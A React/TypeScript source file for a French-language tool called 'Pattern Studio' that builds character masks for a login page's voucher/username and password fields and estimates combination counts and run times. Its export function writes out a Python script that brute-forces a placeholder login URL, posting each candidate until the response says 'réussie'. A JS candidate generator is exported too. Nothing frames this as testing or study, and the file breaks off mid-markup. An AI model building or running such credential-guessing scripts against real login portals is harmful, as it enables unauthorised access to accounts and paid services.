import { useState, useRef, useEffect, useCallback } from 'react'

// ─── Export helpers ───────────────────────────────────────────────────────────

type ExportFormat = 'json' | 'js' | 'python'

function buildExport(fields: Field[], format: ExportFormat): string {
  const cfg = fields.map(f => ({
    label: f.label,
    selector: f.selector,
    inputType: f.inputType,
    pattern: f.chars.map(c => c.type === 'fixed' ? c.fixed || '?' : c.type),
    constraints: f.constraints,
  }))

  if (format === 'json') {
    return JSON.stringify(cfg, null, 2)
  }

  if (format === 'js') {
    const lines: string[] = [
      `// PatternStudio — generated config`,
      `const CONFIG = ${JSON.stringify(cfg, null, 2)};`,
      ``,
      `// Character sets`,
      `const SETS = {`,
      `  lower:   'abcdefghijklmnopqrstuvwxyz',`,
      `  upper:   'ABCDEFGHIJKLMNOPQRSTUVWXYZ',`,
      `  digit:   '0123456789',`,
      `  digit29: '23456789',`,
      `  alnum:   'abcdefghijklmnopqrstuvwxyz0123456789',`,
      `};`,
      ``,
      `function* generateCandidates(pattern) {`,
      `  function* rec(parts, cur) {`,
      `    if (!parts.length) { yield cur; return; }`,
      `    const [head, ...tail] = parts;`,
      `    const chars = head.type === 'fixed' ? [head.value] : [...SETS[head.type]];`,
      `    for (const ch of chars) yield* rec(tail, cur + ch);`,
      `  }`,
      `  yield* rec(pattern, '');`,
      `}`,
      ``,
      `export { CONFIG, SETS, generateCandidates };`,
    ]
    return lines.join('\n')
  }

  // python
  const fieldCfg = cfg[0]
  if (!fieldCfg) return '# No fields configured'
  const patternLiteral = JSON.stringify(fieldCfg.pattern)
  const lines: string[] = [
    `#!/usr/bin/env python3`,
    `"""PatternStudio — generated scanner"""`,
    `import itertools, time, requests`,
    ``,
    `TARGET_URL  = "https://TARGET/login"`,
    `FIELD_SEL   = "${fieldCfg.selector ?? '#username'}"`,
    `DELAY_S     = 0.5`,
    ``,
    `SETS = {`,
    `    "lower":   list("abcdefghijklmnopqrstuvwxyz"),`,
    `    "upper":   list("ABCDEFGHIJKLMNOPQRSTUVWXYZ"),`,
    `    "digit":   list("0123456789"),`,
    `    "digit29": list("23456789"),`,
    `    "alnum":   list("abcdefghijklmnopqrstuvwxyz0123456789"),`,
    `}`,
    ``,
    `PATTERN = ${patternLiteral}`,
    ``,
    `def build_pool(token):`,
    `    return [token] if len(token) == 1 else SETS.get(token, [token])`,
    ``,
    `def candidates():`,
    `    pools = [build_pool(t) for t in PATTERN]`,
    `    for combo in itertools.product(*pools):`,
    `        yield "".join(combo)`,
    ``,
    `def test(candidate):`,
    `    r = requests.post(TARGET_URL,`,
    `        data={"username": candidate, "password": ""},`,
    `        timeout=10)`,
    `    return r`,
    ``,
    `if __name__ == "__main__":`,
    `    for i, c in enumerate(candidates()):`,
    `        print(f"[{i+1:>6}] Testing: {c}", end="\\r")`,
    `        r = test(c)`,
    `        if "réussie" in r.text:`,
    `            print(f"\\n[+] FOUND: {c}")`,
    `            break`,
    `        time.sleep(DELAY_S)`,
  ]
  return lines.join('\n')
}

// ─── Types ────────────────────────────────────────────────────────────────────

type CharType = 'fixed' | 'lower' | 'upper' | 'digit' | 'digit29' | 'alnum'

type Char = {
  id: string
  type: CharType
  fixed: string
}

type Field = {
  id: string
  label: string
  selector: string | null
  inputType: 'TEXT' | 'PASSWORD' | 'EMAIL'
  chars: Char[]
  validated: boolean
  constraints: {
    noConsecutive: boolean
    noRepeat: boolean
    exclude: boolean
    excludeValue: string
  }
}

const CHAR_TYPES: { type: CharType; label: string; example: string; color: string; bg: string; count: number }[] = [
  { type: 'fixed',    label: 'Fixe',    example: 'A',       color: '#94A3B8', bg: 'rgba(148,163,184,0.12)', count: 1  },
  { type: 'lower',    label: 'a–z',     example: 'a–z',     color: '#22D3EE', bg: 'rgba(34,211,238,0.10)',  count: 26 },
  { type: 'upper',    label: 'A–Z',     example: 'A–Z',     color: '#60A5FA', bg: 'rgba(96,165,250,0.10)',  count: 26 },
  { type: 'digit',    label: '0–9',     example: '0–9',     color: '#A78BFA', bg: 'rgba(167,139,250,0.10)', count: 10 },
  { type: 'digit29',  label: '2–9',     example: '2–9',     color: '#C084FC', bg: 'rgba(192,132,252,0.10)', count: 8  },
  { type: 'alnum',    label: 'a–z0–9',  example: 'az09',    color: '#34D399', bg: 'rgba(52,211,153,0.10)',  count: 36 },
]

function charCount(c: Char): number {
  if (c.type === 'fixed') return 1
  return CHAR_TYPES.find(t => t.type === c.type)?.count ?? 1
}

function totalCombos(chars: Char[]): number {
  if (!chars.length) return 0
  return chars.reduce((acc, c) => acc * charCount(c), 1)
}

function entropy(n: number): number {
  return n > 0 ? Math.log2(n) : 0
}

function formatCombos(n: number): string {
  if (n >= 1_000_000) return `${(n / 1_000_000).toFixed(2)}M`
  if (n >= 1_000) return n.toLocaleString('fr-FR')
  return String(n)
}

function estimatedTime(n: number, delayMs = 500): string {
  const ms = n * delayMs
  const s = ms / 1000
  if (s < 60) return `~${Math.round(s)}s`
  const m = Math.floor(s / 60)
  if (m < 60) return `~${m} min`
  return `~${Math.floor(m / 60)}h${m % 60}m`
}

function uid() {
  return Math.random().toString(36).slice(2, 9)
}

// ─── Toggle ───────────────────────────────────────────────────────────────────

function Toggle({ checked, onChange, color = '#22D3EE' }: {
  checked: boolean; onChange: (v: boolean) => void; color?: string
}) {
  return (
    <button
      onClick={() => onChange(!checked)}
      style={{
        width: 34, height: 19,
        borderRadius: 10,
        background: checked ? color : '#1E293B',
        border: `1px solid ${checked ? color : '#334155'}`,
        padding: 0,
        cursor: 'pointer',
        position: 'relative',
        transition: 'background 0.2s, border 0.2s',
        flexShrink: 0,
      }}
    >
      <span style={{
        position: 'absolute',
        top: 1.5,
        left: checked ? 16 : 1.5,
        width: 14, height: 14,
        borderRadius: '50%',
        background: '#fff',
        transition: 'left 0.18s cubic-bezier(.4,0,.2,1)',
        boxShadow: '0 1px 3px rgba(0,0,0,0.35)',
      }} />
    </button>
  )
}

// ─── Char Pill ────────────────────────────────────────────────────────────────

function CharPill({
  char, index, total, onRemove, onChange, dragIndex, onDragStart, onDrop
}: {
  char: Char
  index: number
  total: number
  onRemove: () => void
  onChange: (c: Char) => void
  dragIndex: number | null
  onDragStart: (i: number) => void
  onDrop: (i: number) => void
}) {
  const [open, setOpen] = useState(false)
  const meta = CHAR_TYPES.find(t => t.type === char.type)!

  return (
    <div style={{ position: 'relative', userSelect: 'none' }}>
      <div
        draggable
        onDragStart={() => onDragStart(index)}
        onDragOver={e => e.preventDefault()}
        onDrop={() => onDrop(index)}
        style={{
          display: 'flex', flexDirection: 'column', alignItems: 'center', gap: 3,
          cursor: 'grab',
          opacity: dragIndex === index ? 0.4 : 1,
        }}
      >
        <span style={{
          fontSize: 9, color: '#334155',
          fontFamily: 'JetBrains Mono', fontWeight: 600,
          letterSpacing: '0.04em',
        }}>P{index + 1}</span>
        <div
          onClick={() => setOpen(o => !o)}
          style={{
            padding: '5px 11px',
            borderRadius: 20,
            background: meta.bg,
            border: `1.5px solid ${open ? meta.color : meta.color + '55'}`,
            color: meta.color,
            fontFamily: 'JetBrains Mono',
            fontSize: 11, fontWeight: 700,
            whiteSpace: 'nowrap',
            cursor: 'pointer',
            transition: 'border-color 0.15s',
            boxShadow: open ? `0 0 0 2px ${meta.color}22` : 'none',
          }}
        >
          {char.type === 'fixed' ? `'${char.fixed || '?'}'` : meta.label}
        </div>
        <button
          onClick={onRemove}
          style={{
            width: 14, height: 14,
            borderRadius: '50%',
            background: 'rgba(239,68,68,0.15)',
            border: '1px solid rgba(239,68,68,0.25)',
            color: '#F87171',
            fontSize: 10, lineHeight: 1,
            cursor: 'pointer', display: 'flex',
            alignItems: 'center', justifyContent: 'center',
            padding: 0,
          }}
        >×</button>
      </div>

      {/* Dropdown */}
      {open && (
        <div style={{
          position: 'absolute', top: '100%', left: '50%',
          transform: 'translateX(-50%)',
          zIndex: 50, marginTop: 6,
          background: '#131929',
          border: '1px solid #334155',
          borderRadius: 8,
          padding: 8,
          boxShadow: '0 8px 24px rgba(0,0,0,0.5)',
          minWidth: 140,
        }}>
          {CHAR_TYPES.map(t => (
            <div
              key={t.type}
              onClick={() => { onChange({ ...char, type: t.type }); setOpen(false) }}
              style={{
                padding: '5px 8px',
                borderRadius: 5,
                cursor: 'pointer',
                display: 'flex', alignItems: 'center', gap: 8,
                background: char.type === t.type ? t.bg : 'transparent',
                transition: 'background 0.1s',
              }}
            >
              <span style={{
                width: 28, height: 18,
                borderRadius: 4,
                background: t.bg,
                border: `1px solid ${t.color}44`,
                color: t.color,
                fontFamily: 'JetBrains Mono',
                fontSize: 9, fontWeight: 700,
                display: 'flex', alignItems: 'center', justifyContent: 'center',
              }}>{t.example}</span>
              <span style={{ fontSize: 11, color: char.type === t.type ? t.color : '#94A3B8' }}>{t.label}</span>
            </div>
          ))}
          {char.type === 'fixed' && (
            <div style={{ marginTop: 6, borderTop: '1px solid #1E293B', paddingTop: 6 }}>
              <input
                value={char.fixed}
                onChange={e => onChange({ ...char, fixed: e.target.value.slice(-1) })}
                maxLength={1}
                placeholder="char"
                autoFocus
                style={{
                  width: '100%', padding: '4px 8px',
                  background: '#1E293B', border: '1px solid #334155',
                  borderRadius: 5, color: '#CBD5E1',
                  fontFamily: 'JetBrains Mono', fontSize: 12, textAlign: 'center',
                  outline: 'none',
                }}
              />
            </div>
          )}
        </div>
      )}
    </div>
  )
}

// ─── Field Card ───────────────────────────────────────────────────────────────

function FieldSummaryCard({ field, isActive, onClick }: {
  field: Field; isActive: boolean; onClick: () => void
}) {
  const combo = totalCombos(field.chars)
  return (
    <div
      onClick={onClick}
      style={{
        padding: '10px 12px',
        borderRadius: 7,
        border: `1px solid ${isActive ? '#22D3EE44' : field.validated ? 'rgba(52,211,153,0.3)' : '#334155'}`,
        background: isActive ? 'rgba(34,211,238,0.05)' : field.validated ? 'rgba(52,211,153,0.04)' : '#131929',
        cursor: 'pointer',
        transition: 'all 0.15s',
        display: 'flex', alignItems: 'center', gap: 10,
      }}
    >
      <div style={{
        width: 28, height: 28, borderRadius: 6, flexShrink: 0,
        background: field.validated ? 'rgba(52,211,153,0.15)' : isActive ? 'rgba(34,211,238,0.12)' : '#1E293B',
        border: `1px solid ${field.validated ? 'rgba(52,211,153,0.4)' : isActive ? 'rgba(34,211,238,0.3)' : '#334155'}`,
        display: 'flex', alignItems: 'center', justifyContent: 'center',
        fontSize: 13,
      }}>
        {field.validated ? '✓' : isActive ? '◉' : '○'}
      </div>
      <div style={{ flex: 1, minWidth: 0 }}>
        <div style={{ fontSize: 11, fontWeight: 600, color: field.validated ? '#34D399' : isActive ? '#22D3EE' : '#CBD5E1' }}>
          {field.label}
        </div>
        <div style={{
          fontSize: 10, color: '#475569',
          fontFamily: 'JetBrains Mono',
          overflow: 'hidden', textOverflow: 'ellipsis', whiteSpace: 'nowrap',
          marginTop: 2,
        }}>
          {field.selector ?? 'Non ciblé'}
          {field.chars.length > 0 && ` · ${formatCombos(combo)} combos`}
        </div>
      </div>
      {field.validated && (
        <div style={{
          fontSize: 9, fontWeight: 700, letterSpacing: '0.06em',
          color: '#34D399', background: 'rgba(52,211,153,0.12)',
          border: '1px solid rgba(52,211,153,0.25)',
          padding: '2px 7px', borderRadius: 10,
        }}>VALIDÉ</div>
      )}
    </div>
  )
}

// ─── Export Modal ─────────────────────────────────────────────────────────────

function ExportModal({ fields, onClose }: { fields: Field[]; onClose: () => void }) {
  const [format, setFormat] = useState<ExportFormat>('json')
  const [copied, setCopied] = useState(false)
  const code = buildExport(fields, format)

  function copy() {
    navigator.clipboard.writeText(code).then(() => {
      setCopied(true)
      setTimeout(() => setCopied(false), 1800)
    })
  }

  const TABS: { id: ExportFormat; label: string; color: string }[] = [
    { id: 'json',   label: 'JSON',   color: '#FBBF24' },
    { id: 'js',     label: 'JS',     color: '#22D3EE' },
    { id: 'python', label: 'Python', color: '#34D399' },
  ]

  return (
    <div
      onClick={onClose}
      style={{
        position: 'fixed', inset: 0, zIndex: 100,
        background: 'rgba(0,0,0,0.7)',
        display: 'flex', alignItems: 'flex-end',
        backdropFilter: 'blur(4px)',
      }}
    >
      <div
        onClick={e => e.stopPropagation()}
        style={{
          width: '100%',
          background: '#0F1829',
          border: '1px solid #1E293B',
          borderRadius: '12px 12px 0 0',
          display: 'flex', flexDirection: 'column',
          maxHeight: '82vh',
        }}
      >
        {/* Header */}
        <div style={{
          padding: '14px 16px 12px',
          borderBottom: '1px solid #1E293B',
          display: 'flex', alignItems: 'center', justifyContent: 'space-between',
        }}>
          <div>
            <div style={{ fontSize: 13, fontWeight: 700, color: '#E2E8F0' }}>Exporter la configuration</div>
            <div style={{ fontSize: 10, color: '#334155', marginTop: 2 }}>
              {fields.filter(f => f.validated).length}/{fields.length} champ(s) validé(s)
            </div>
          </div>
          <button
            onClick={onClose}
            style={{
              width: 28, height: 28, borderRadius: 6,
              background: '#1E293B', border: '1px solid #334155',
              color: '#475569', fontSize: 14, cursor: 'pointer',
              display: 'flex', alignItems: 'center', justifyContent: 'center',
            }}
          >✕</button>
        </div>

        {/* Format tabs */}
        <div style={{
          display: 'flex', gap: 6, padding: '10px 16px',
          borderBottom: '1px solid #1E293B',
        }}>
          {TABS.map(t => (
            <button
              key={t.id}
              onClick={() => setFormat(t.id)}
              style={{
                padding: '5px 14px', borderRadius: 20,
                border: `1px solid ${format === t.id ? t.color + '55' : '#334155'}`,
                background: format === t.id ? t.color + '15' : '#1E293B',
                color: format === t.id ? t.color : '#475569',
                fontSize: 11, fontWeight: 700,
                fontFamily: 'JetBrains Mono',
                cursor: 'pointer', transition: 'all 0.15s',
                letterSpacing: '0.04em',
              }}
            >{t.label}</button>
          ))}
        </div>

        {/* Code area */}
        <div style={{ flex: 1, overflowY: 'auto', padding: '12px 16px' }}>
          <pre style={{
            margin: 0, padding: '12px',
            background: '#0B0F19',
            border: '1px solid #1E293B',
            borderRadius: 8,
            fontFamily: 'JetBrains Mono, monospace',
            fontSize: 10.5, lineHeight: 1.7,
            color: '#94A3B8',
            whiteSpace: 'pre',
            overflowX: 'auto',
            tabSize: 2,
          }}>
            <code>{code}</code>
          </pre>
        </div>

        {/* Actions */}
        <div style={{
          padding: '12px 16px 16px',
          borderTop: '1px solid #1E293B',
          display: 'flex', gap: 8,
        }}>
          <button
            onClick={copy}
            style={{
              flex: 1, padding: '10px',
              borderRadius: 7,
              border: `1px solid ${copied ? 'rgba(52,211,153,0.5)' : 'rgba(34,211,238,0.4)'}`,
              background: copied ? 'rgba(52,211,153,0.1)' : 'rgba(34,211,238,0.08)',
              color: copied ? '#34D399' : '#22D3EE',
              fontSize: 12, fontWeight: 700, cursor: 'pointer',
              display: 'flex', alignItems: 'center', justifyContent: 'center', gap: 7,
              transition: 'all 0.2s',
            }}
          >
            <span>{copied ? '✓' : '⎘'}</span>
            {copied ? 'Copié !' : 'Copier le code'}
          </button>
          <button
            onClick={() => {
              const blob = new Blob([code], { type: 'text/plain' })
              const a = document.createElement('a')
              a.href = URL.createObjectURL(blob)
              a.download = `pattern-studio-config.${format === 'json' ? 'json' : format === 'js' ? 'js' : 'py'}`
              a.click()
            }}
            style={{
              padding: '10px 16px',
              borderRadius: 7,
              border: '1px solid #334155',
              background: '#1E293B',
              color: '#94A3B8',
              fontSize: 12, fontWeight: 600, cursor: 'pointer',
              display: 'flex', alignItems: 'center', justifyContent: 'center', gap: 7,
            }}
          >
            <span>↓</span> Télécharger
          </button>
        </div>
      </div>
    </div>
  )
}

// ─── Main App ─────────────────────────────────────────────────────────────────

const INITIAL_FIELDS: Field[] = [
  {
    id: 'f1', label: 'Identifiant / Voucher',
    selector: 'input#inputUsername', inputType: 'TEXT',
    chars: [], validated: false,
    constraints: { noConsecutive: true, noRepeat: true, exclude: false, excludeValue: '' },
  },
  {
    id: 'f2', label: 'Mot de passe',
    selector: 'input[type="password"]', inputType: 'PASSWORD',
    chars: [], validated: false,
    constraints: { noConsecutive: false, noRepeat: false, exclude: false, excludeValue: '' },
  },
]

export default function App() {
  const [active, setActive] = useState(false)
  const [fields, setFields] = useState<Field[]>(INITIAL_FIELDS)
  const [currentIndex, setCurrentIndex] = useState(0)
  const [dragIndex, setDragIndex] = useState<number | null>(null)
  const [showPicker, setShowPicker] = useState(false)
  const [showExport, setShowExport] = useState(false)

  const field = fields[currentIndex]
  const validatedCount = fields.filter(f => f.validated).length

  function updateField(fn: (f: Field) => Field) {
    setFields(fs => fs.map((f, i) => i === currentIndex ? fn(f) : f))
  }

  function addChar(type: CharType) {
    updateField(f => ({
      ...f,
      chars: [...f.chars, { id: uid(), type, fixed: type === 'fixed' ? '?' : '' }],
    }))
  }

  function removeChar(id: string) {
    updateField(f => ({ ...f, chars: f.chars.filter(c => c.id !== id) }))
  }

  function changeChar(id: string, updated: Char) {
    updateField(f => ({ ...f, chars: f.chars.map(c => c.id === id ? updated : c) }))
  }

  function moveChar(from: number, to: number) {
    updateField(f => {
      const chars = [...f.chars]
      const [item] = chars.splice(from, 1)
      chars.splice(to, 0, item)
      return { ...f, chars }
    })
    setDragIndex(null)
  }

  function validate() {
    updateField(f => ({ ...f, validated: true }))
    if (currentIndex < fields.length - 1) {
      setTimeout(() => setCurrentIndex(i => i + 1), 300)
    }
  }

  function setConstraint(key: string, val: boolean | string) {
    updateField(f => ({
      ...f,
      constraints: { ...f.constraints, [key]: val },
    }))
  }

  const combo = totalCombos(field.chars)
  const bits = entropy(combo)
  const entropyColor = bits === 0 ? '#334155' : bits < 10 ? '#EF4444' : bits < 20 ? '#FBBF24' : bits < 40 ? '#22D3EE' : '#34D399'
  const entropyLabel = bits === 0 ? '—' : bits < 10 ? 'Très faible' : bits < 20 ? 'Faible' : bits < 40 ? 'Modéré' : 'Fort'

  return (
    <div style={{
      width: 400, minHeight: '100vh',
      background: '#0B0F19',
      fontFamily: "'Inter', system-ui, sans-serif",
      display: 'flex', flexDirection: 'column',
      color: '#CBD5E1',
    }}>
      {showExport && <ExportModal fields={fields} onClose={() => setShowExport(false)} />}

      {/* ── Header ── */}
      <div style={{
        padding: '10px 14px',
        background: '#0D1423',
        borderBottom: '1px solid #1E293B',
        display: 'flex', alignItems: 'center', justifyContent: 'space-between',
      }}>
        <div style={{ display: 'flex', alignItems: 'center', gap: 9 }}>
          <div style={{
            width: 30, height: 30, borderRadius: 7, flexShrink: 0,
            background: 'linear-gradient(135deg, #22D3EE22, #A78BFA22)',
            border: '1px solid #22D3EE33',
            display: 'flex', alignItems: 'center', justifyContent: 'center',
            fontSize: 15,
          }}>⊚</div>
          <div>
            <div style={{ fontSize: 12, fontWeight: 700, color: '#E2E8F0', letterSpacing: '-0.01em' }}>
              Pattern Studio
            </div>
            <div style={{ fontSize: 9, color: '#334155', fontFamily: 'JetBrains Mono', letterSpacing: '0.08em', marginTop: 1 }}>
              UX BUILDER · v0.4
            </div>
          </div>
        </div>

        <div style={{ display: 'flex', alignItems: 'center', gap: 8 }}>
          <button
            onClick={() => setShowExport(true)}
            title="Exporter la configuration"
            style={{
              width: 30, height: 30, borderRadius: 6,
              background: '#1E293B',
              border: '1px solid #334155',
              color: '#475569',
              fontSize: 13, cursor: 'pointer',
              display: 'flex', alignItems: 'center', justifyContent: 'center',
              transition: 'all 0.15s',
            }}
            onMouseEnter={e => {
              (e.currentTarget as HTMLButtonElement).style.color = '#22D3EE'
              ;(e.currentTarget as HTMLButtonElement).style.borderColor = 'rgba(34,211,238,0.4)'
            }}
            onMouseLeave={e => {
              (e.currentTarget as HTMLButtonElement).style.color = '#475569'
              ;(e.currentTarget as HTMLButtonElement).style.borderColor = '#334155'
            }}
          >⬆</button>
          <button
            onClick={() => setActive(a => !a)}
            style={{
              padding: '5px 12px',
              borderRadius: 20,
              border: `1px solid ${active ? 'rgba(52,211,153,0.5)' : '#334155'}`,
              background: active ? 'rgba(52,211,153,0.12)' : '#1E293B',
              color: active ? '#34D399' : '#475569',
              fontSize: 10, fontWeight: 700,
              cursor: 'pointer',
              letterSpacing: '0.04em',
              display: 'flex', alignItems: 'center', gap: 6,
              transition: 'all 0.2s',
            }}
          >
            <span style={{
              width: 6, height: 6, borderRadius: '50%',
              background: active ? '#34D399' : '#334155',
              boxShadow: active ? '0 0 5px #34D399' : 'none',
              transition: 'all 0.2s',
            }} />
            {active ? 'Actif (Échap)' : '+ Activer'}
          </button>
        </div>
      </div>

      {/* ── Field navigation header ── */}
      <div style={{
        padding: '12px 14px 10px',
        background: '#0F1829',
        borderBottom: '1px solid #1E293B',
      }}>
        <div style={{ display: 'flex', alignItems: 'center', justifyContent: 'space-between', marginBottom: 10 }}>
          <div style={{ display: 'flex', alignItems: 'center', gap: 8 }}>
            <span style={{
              fontSize: 9, fontWeight: 800, letterSpacing: '0.1em',
              color: '#22D3EE',
              background: 'rgba(34,211,238,0.1)',
              border: '1px solid rgba(34,211,238,0.25)',
              padding: '2px 8px', borderRadius: 4,
            }}>CHAMP #{currentIndex + 1}</span>
            <span style={{ fontSize: 11, color: '#475569', fontFamily: 'JetBrains Mono' }}>
              {currentIndex + 1} / {fields.length}
            </span>
          </div>
          <div style={{ display: 'flex', gap: 4 }}>
            {[0, 1].map(i => (
              <button
                key={i}
                onClick={() => setCurrentIndex(i)}
                style={{
                  width: 22, height: 22, borderRadius: 5,
                  border: `1px solid ${i === currentIndex ? '#22D3EE44' : '#334155'}`,
                  background: i === currentIndex ? 'rgba(34,211,238,0.08)' : '#1E293B',
                  color: i === currentIndex ? '#22D3EE' : '#475569',
                  fontSize: 11, cursor: 'pointer',
                  display: 'flex', alignItems: 'center', justifyContent: 'center',
                }}
              >{i === 0 ? '‹' : '›'}</button>
            ))}
          </div>
        </div>

        {/* Detected field pill */}
        {field.selector ? (
          <div style={{
            display: 'flex', alignItems: 'center', gap: 8,
            padding: '7px 10px',
            borderRadius: 6,
            background: '#131929',
            border: '1px solid rgba(167,139,250,0.25)',
          }}>
            <span style={{
              fontSize: 9, padding: '2px 6px', borderRadius: 3,
              background: 'rgba(34,211,238,0.1)', color: '#22D3EE',
              fontFamily: 'JetBrains Mono', fontWeight: 700, letterSpacing: '0.04em',
              flexShrink: 0,
            }}>⚡</span>
            <span style={{
              fontFamily: 'JetBrains Mono', fontSize: 11, color: '#A78BFA',
              flex: 1, overflow: 'hidden', textOverflow: 'ellipsis', whiteSpace: 'nowrap',
            }}>{field.selector}</span>
            <span style={{
              fontSize: 9, padding: '1px 6px', borderRadius: 3,
              background: 'rgba(148,163,184,0.08)', color: '#475569',
              fontFamily: 'JetBrains Mono', fontWeight: 600, letterSpacing: '0.06em',
              flexShrink: 0,
            }}>{field.inputType}</span>
          </div>
        ) : (
          <button
            onClick={() => setShowPicker(true)}
            style={{
              width: '100%', padding: '8px 12px',
              borderRadius: 6, border: '1px dashed #334155',
              background: 'transparent', color: '#475569',
              fontSize: 11, cursor: 'pointer',
              display: 'flex', alignItems: 'center', justifyContent: 'center', gap: 6,
            }}
          >
            <span style={{ fontSize: 13 }}>⊕</span>
            Pointez un input…
          </button>
        )}
      </div>

      {/* ── Scrollable content ── */}
      <div style={{ flex: 1, overflowY: 'auto', padding: '14px' }}>

        {/* STRUCTURE DES CARACTÈRES */}
        <section style={{ marginBottom: 16 }}>
          <div style={{
            display: 'flex', alignItems: 'center', justifyContent: 'space-between',
            marginBottom: 10,
          }}>
            <span style={{
              fontSize: 9, fontWeight: 700, letterSpacing: '0.1em',
              color: '#475569', textTransform: 'uppercase',
            }}>Structure des caractères</span>
            {field.chars.length > 0 && (
              <span style={{
                fontSize: 9, color: '#334155',
                fontFamily: 'JetBrains Mono',
              }}>{field.chars.length} pos.</span>
            )}
          </div>

          {field.chars.length === 0 ? (
            <div style={{
              padding: '20px',
              borderRadius: 8,
              border: '1px dashed #1E293B',
              background: '#0D1423',
              textAlign: 'center',
            }}>
              <div style={{ fontSize: 20, marginBottom: 8, opacity: 0.3 }}>◫</div>
              <div style={{ fontSize: 11, color: '#334155', marginBottom: 2 }}>Aucun caractère défini</div>
              <div style={{ fontSize: 10, color: '#1E293B' }}>
                Cliquez sur <strong style={{ color: '#475569' }}>+ Caractère</strong> pour construire votre motif
              </div>
            </div>
          ) : (
            <div style={{
              padding: '12px',
              borderRadius: 8,
              background: '#0D1423',
              border: '1px solid #1E293B',
              marginBottom: 8,
            }}>
              <div style={{
                display: 'flex', flexWrap: 'wrap', gap: 10,
                minHeight: 60, alignItems: 'flex-start',
              }}>
                {field.chars.map((c, i) => (
                  <CharPill
                    key={c.id}
                    char={c} index={i} total={field.chars.length}
                    onRemove={() => removeChar(c.id)}
                    onChange={updated => changeChar(c.id, updated)}
                    dragIndex={dragIndex}
                    onDragStart={setDragIndex}
                    onDrop={to => moveChar(dragIndex!, to)}
                  />
                ))}
              </div>

              {/* Pattern preview */}
              <div style={{
                marginTop: 10,
                padding: '6px 10px',
                borderRadius: 5,
                background: '#131929',
                border: '1px solid #1E293B',
                display: 'flex', alignItems: 'center', gap: 6, flexWrap: 'wrap',
              }}>
                <span style={{ fontSize: 9, color: '#334155', fontFamily: 'JetBrains Mono', flexShrink: 0 }}>MASQUE</span>
                <span style={{ fontSize: 9, color: '#1E293B' }}>·</span>
                {field.chars.map((c, i) => {
                  const meta = CHAR_TYPES.find(t => t.type === c.type)!
                  return (
                    <span key={c.id} style={{
                      fontFamily: 'JetBrains Mono', fontSize: 10,
                      color: meta.color, fontWeight: 600,
                    }}>
                      {c.type === 'fixed' ? (c.fixed || '?') : `[${meta.label}]`}
                    </span>
                  )
                })}
              </div>
            </div>
          )}

          {/* Add char buttons */}
          <div style={{ display: 'flex', flexWrap: 'wrap', gap: 6 }}>
            {CHAR_TYPES.map(t => (
              <button
                key={t.type}
                onClick={() => addChar(t.type)}
                style={{
                  padding: '4px 10px',
                  borderRadius: 20,
                  border: `1px solid ${t.color}33`,
                  background: t.bg,
                  color: t.color,
                  fontSize: 10, fontWeight: 600,
                  fontFamily: 'JetBrains Mono',
                  cursor: 'pointer',
                  transition: 'all 0.15s',
                  letterSpacing: '0.02em',
                }}
              >+ {t.type === 'fixed' ? 'Fixe' : t.label}</button>
            ))}
          </div>
        </section>

        {/* RÈGLES & CONTRAINTES */}
        <section style={{ marginBottom: 16 }}>
          <div style={{
            fontSize: 9, fontWeight: 700, letterSpacing: '0.1em',
            color: '#475569', textTransform: 'uppercase', marginBottom: 10,
          }}>Règles & Contraintes</div>

          <div style={{
            borderRadius: 8, border: '1px solid #1E293B',
            background: '#0D1423', overflow: 'hidden',
          }}>
            {[
              { key: 'noConsecutive', label: 'Pas de lettres consécutives', sub: 'ab, bc…', color: '#22D3EE' },
              { key: 'noRepeat', label: 'Pas de doublon consécutif', sub: 'aa, 99…', color: '#22D3EE' },
              { key: 'exclude', label: 'Exclure des caractères', sub: null, color: '#A78BFA' },
            ].map(({ key, label, sub, color }, idx, arr) => (
              <div key={key}>
                <div style={{
                  padding: '10px 12px',
                  display: 'flex', alignItems: 'center', justifyContent: 'space-between', gap: 10,
                }}>
                  <div style={{ flex: 1 }}>
                    <div style={{ fontSize: 12, color: '#CBD5E1' }}>
                      {label}
                      {sub && (
                        <span style={{
                          marginLeft: 6, fontSize: 9,
                          fontFamily: 'JetBrains Mono', color: '#334155',
                        }}>{sub}</span>
                      )}
                    </div>
                  </div>
                  <Toggle
                    checked={field.constraints[key as keyof typeof field.constraints] as boolean}
                    onChange={v => setConstraint(key, v)}
                    color={color}
                  />
                </div>
                {key === 'exclude' && field.constraints.exclude && (
                  <div style={{ padding: '0 12px 10px' }}>
                    <input
                      value={field.constraints.excludeValue}
                      onChange={e => setConstraint('excludeValue', e.target.value)}
                      placeholder="ex: 0, 1, l, o, i"
                      style={{
                        width: '100%', padding: '6px 10px',
                        background: '#131929',
                        border: '1px solid rgba(167,139,250,0.3)',
                        borderRadius: 5, color: '#A78BFA',
                        fontFamily: 'JetBrains Mono', fontSize: 11,
                        outline: 'none',
                      }}
                    />
                  </div>
                )}
                {idx < arr.length - 1 && (
                  <div style={{ height: 1, background: '#1E293B', margin: '0 12px' }} />
                )}
              </div>
            ))}
          </div>
        </section>

        {/* COMBINAISONS ESTIMÉES */}
        <section style={{ marginBottom: 16 }}>
          <div style={{
            fontSize: 9, fontWeight: 700, letterSpacing: '0.1em',
            color: '#475569', textTransform: 'uppercase', marginBottom: 10,
          }}>Analyse combinatoire</div>

          <div style={{
            borderRadius: 8, border: `1px solid ${entropyColor}22`,
            background: '#0D1423', padding: '12px',
          }}>
            {/* Entropy bar */}
            <div style={{ marginBottom: 12 }}>
              <div style={{ display: 'flex', justifyContent: 'space-between', marginBottom: 6 }}>
                <span style={{ fontSize: 10, color: '#475569' }}>Entropie</span>
                <span style={{
                  fontSize: 10, fontFamily: 'JetBrains Mono',
                  color: entropyColor, fontWeight: 600,
                }}>
                  {bits > 0 ? `${bits.toFixed(1)} bits` : '—'} · {entropyLabel}
                </span>
              </div>
              <div style={{ height: 5, borderRadius: 3, background: '#1E293B', overflow: 'hidden' }}>
                <div style={{
                  height: '100%',
                  width: `${Math.min(100, (bits / 60) * 100)}%`,
                  background: `linear-gradient(90deg, ${entropyColor}77, ${entropyColor})`,
                  borderRadius: 3, transition: 'width 0.3s',
                }} />
              </div>
            </div>

            <div style={{ display: 'grid', gridTemplateColumns: '1fr 1fr', gap: 8 }}>
              {[
                { label: 'Combinaisons valides', value: combo > 0 ? formatCombos(combo) : '0', color: '#CBD5E1' },
                { label: 'Temps estimé (500ms)', value: combo > 0 ? estimatedTime(combo) : '—', color: '#94A3B8' },
              ].map(({ label, value, color }) => (
                <div key={label} style={{
                  padding: '9px 10px', borderRadius: 6,
                  background: '#131929', border: '1px solid #1E293B',
                }}>
                  <div style={{ fontSize: 9, color: '#334155', marginBottom: 4, letterSpacing: '0.04em' }}>{label}</div>
                  <div style={{
